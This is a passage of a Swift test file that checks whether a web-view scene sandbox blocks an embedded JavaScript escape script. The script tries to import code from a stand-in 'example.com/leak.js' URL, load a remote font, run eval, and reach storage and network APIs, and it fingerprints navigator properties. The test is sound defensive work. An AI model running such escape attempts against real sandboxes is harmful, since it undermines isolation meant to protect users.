        let controller = try controller("pump-station", seen: seen, runtime: "2.3.0", sceneScripts: true, source: Self.escape)
        let window = UIWindow(windowScene: scene)
        window.rootViewController = UIHostingController(rootView: ScrollView { AegisSurface(controller: controller) })
        window.makeKeyAndVisible()
        defer {
            controller.dispose()
            window.isHidden = true
            previousKey?.makeKey()
        }
        var text = ""
        let deadline = Date().addingTimeInterval(40)
        while Date() < deadline, !text.contains("ran ") {
            window.rootViewController?.view.layoutIfNeeded()
            try await Task.sleep(nanoseconds: 100_000_000)
            if controller.phase == .ready, let webView = controller.webView {
                text = try await evaluate(webView, "return document.body.innerText") as? String ?? ""
            }
        }
        XCTAssertEqual(text.trimmingCharacters(in: .whitespacesAndNewlines),
                       "ran control; names ; device constructor,hardwareConcurrency,language,languages,platform,userAgent",
                       "statuses \(seen.statuses)")
    }

    /// Everything a scene could try to reach the network, storage or new code with. The first must work.
    private static let escape = """
        async function scene({ send }) {
          const ran = [], attempt = async (name, run) => { try { await run(); ran.push(name); } catch (_) { /* refused */ } };
          await attempt('control', () => 1);
          await attempt('import', () => import('https://example.com/leak.js'));
          await attempt('font', () => new FontFace('x', 'url(https://example.com/leak.woff)').load());
          await attempt('eval', () => (0, eval)('1'));
          await attempt('function', () => new Function('return 1')());
          await attempt('files', () => navigator.storage.getDirectory());
          await attempt('locks', () => navigator.locks.request('x', () => 1));
          await attempt('database', () => indexedDB.open('x'));
          const names = ['fetch', 'XMLHttpRequest', 'WebSocket', 'WebTransport', 'EventSource', 'importScripts', 'Worker', 'BroadcastChannel', 'indexedDB', 'caches', 'cookieStore', 'postMessage'].filter(name => typeof self[name] !== 'undefined');
          const device = [];
          for (let at = Object.getPrototypeOf(navigator); at !== Object.prototype; at = Object.getPrototypeOf(at)) device.push(...Object.getOwnPropertyNames(at));
          send('tried', 'ran ' + ran.join() + '; names ' + names.join() + '; device ' + device.sort().join());
        }
        function App() {
          const [tried, setTried] = useState('waiting');
          return React.createElement('div', null, React.createElement(ThreeScene, { draw: scene, onEvent: (name, data) => setTried(data) }), React.createElement('p', null, tried));
        }
        globalThis.__lpMount(App);
        """
}
